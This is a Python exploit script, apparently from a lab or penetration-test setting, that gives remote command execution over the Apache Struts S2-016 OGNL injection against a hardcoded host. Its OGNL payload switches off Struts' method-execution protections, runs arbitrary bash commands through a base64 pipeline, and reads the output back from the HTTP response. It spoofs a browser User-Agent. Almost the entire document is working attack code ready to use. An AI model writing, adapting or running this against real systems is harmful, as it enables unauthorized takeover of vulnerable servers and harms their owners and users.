#!/usr/bin/env python3
"""Robust command executor over S2-016 OGNL RCE on 10.80.7.2:8080.
Usage: python3 rce.py "cmd1; cmd2"
       (as module) from rce import run
Output is base64-encoded remotely to survive binary/charset issues.
"""
import base64, http.client, sys, urllib.parse

HOST, PORT, PATH = "10.80.7.2", 8080, "/showcase.action"

def _ognl(b64script):
    return (
        "#context['xwork.MethodAccessor.denyMethodExecution']=false,"
        "#f=#_memberAccess.getClass().getDeclaredField('allowStaticMethodAccess'),"
        "#f.setAccessible(true),"
        "#f.set(#_memberAccess,true),"
        "#a=@java.lang.Runtime@getRuntime().exec('bash -c {echo," + b64script + "}|{base64,-d}|bash'),"
        "#a.waitFor(),"
        "#b=new java.io.InputStreamReader(#a.getInputStream()),"
        "#c=new java.io.BufferedReader(#b),"
        "#d=new char[120000],"
        "#n=#c.read(#d),"
        "#out=@org.apache.struts2.ServletActionContext@getResponse().getWriter(),"
        "#out.println('__ZXX__'+new java.lang.String(#d,0,#n)+'__ZZX__'),"
        "#out.close()"
    )

def run(cmd, timeout=60):
    script = "{ " + cmd + " ; } 2>&1 | base64 -w0"
    b64 = base64.b64encode(script.encode()).decode().replace("\n", "")
    param = "redirect:" + "${" + _ognl(b64) + "}"
    q = PATH + "?" + urllib.parse.quote(param, safe="")
    conn = http.client.HTTPConnection(HOST, PORT, timeout=timeout)
    conn.request("GET", q, headers={"User-Agent": "Mozilla/5.0", "Connection": "close"})
    r = conn.getresponse()
    body = r.read().decode("utf-8", "replace")
    conn.close()
    if "__ZXX__" in body and "__ZZX__" in body:
        s = body.find("__ZXX__") + len("__ZXX__")
        e = body.find("__ZZX__")
        payload = body[s:e].strip()
        try:
            # output itself is base64 of the base64 of the command output? No: script pipes through base64 once,
            # so the process stdout is base64 of output. Decode once.
            return r.status, base64.b64decode(payload).decode("utf-8", "replace")
        except Exception as ex:
            return r.status, "<decode-fail:%s> raw=%r" % (ex, payload[:300])
    return r.status, "<no marker>"

if __name__ == "__main__":
    cmd = " ".join(sys.argv[1:]) if len(sys.argv) > 1 else "id"
    st, out = run(cmd)
    print("[[HTTP %s]]" % st)
    print(out)
